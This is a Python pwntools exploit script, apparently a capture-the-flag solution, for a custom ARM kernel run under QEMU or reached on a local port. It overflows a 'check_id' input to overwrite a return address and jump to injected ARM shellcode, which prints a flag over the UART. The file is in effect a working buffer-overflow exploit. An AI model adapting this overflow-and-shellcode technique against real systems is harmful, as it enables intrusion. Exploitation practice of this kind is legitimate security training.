from pwn import *
from os import path

# This allows call arguments to change the start method
def start(argv=[], *a, **kw):
    if args.GDB:
        qemu_cmd = [
            "qemu-system-arm",
            "-M", "virt",
            "-cpu", "cortex-a15",
            "-kernel", exe.path,
            "-nographic",
            "-monitor", "none",
            "-s", "-S"
        ]
        qemu_process = process(qemu_cmd)
        sleep(0.5)

        script_path = "/tmp/gdbscript"
        with open(script_path, "w") as f:
            f.write(gdbscript + "\n")
        gdb_cmd = f"{context.gdb_binary} {exe.path} -x {script_path}"
        run_in_new_terminal(gdb_cmd)
        
        return qemu_process

    elif args.REMOTE:
        if not IP or not PORT:
            print("The remote connection parameters have not been set.")
            exit(-1)
        return remote(IP, PORT, ssl=SSL, *a, **kw)

    else:
        qemu_cmd = [
            "qemu-system-arm",
            "-M", "virt",
            "-cpu", "cortex-a15",
            "-kernel", exe.path,
            "-nographic",
            "-monitor", "none"
        ]

        return process(qemu_cmd)

    
# This sets the pwntools logging level (error/warning/info/debug)
context.log_level = "error"
# This sets the terminal used for GDB
context.terminal = ["alacritty", "-e", "sh", "-c"]
# Using gdb
context.gdb_binary = "gdb"
# Setting the architecture
context.arch = "arm"
context.bits = 32

# This finds the target binary
target = "build/kernel.elf"
if not path.exists(target):
    print(f"Could not find the target binary: {target}")
    exit(-1)
exe = context.binary = ELF(target, checksec=False)

# This tells GDB whether to use ASLR and sets the GDB commands
ASLR = False
gdbscript = f"""
set architecture arm
target remote localhost:1234
symbol-file {exe.path}
b *(0x401006d0)
layout asm
layout reg
continue
""".format(**locals())

# This sets the remote connection parameters
IP = "localhost"
PORT = 3337
SSL = False

# ===========================================================
#                    EXPLOIT FUNCTIONS
# ===========================================================

UART_OBJECT = 0x40106eb0
FLAG_ADDR = 0x40105a3c
PL011_WRITE_STRING = 0x40100e3c

SHELLCODE_ADDRESS = 0x40106c98
SHELLCODE = asm(f"""
ldr r0, ={hex(UART_OBJECT)}
ldr r1, ={hex(FLAG_ADDR)}
ldr r2, ={hex(PL011_WRITE_STRING)}
bx r2
""")

# ===========================================================
#                      EXPLOIT MAIN
# ===========================================================
if __name__ == "__main__":
    io = start()

    payload = b"check_id "
    payload += b"ffff"
    payload += b"ffff"
    payload += b"00"*88
    payload += p32(SHELLCODE_ADDRESS).hex().encode()
    payload += SHELLCODE.hex().encode()

    io.recvuntil(b">")
    io.sendline(payload)

    io.recvline()
    print(io.recv().decode())
    io.close()
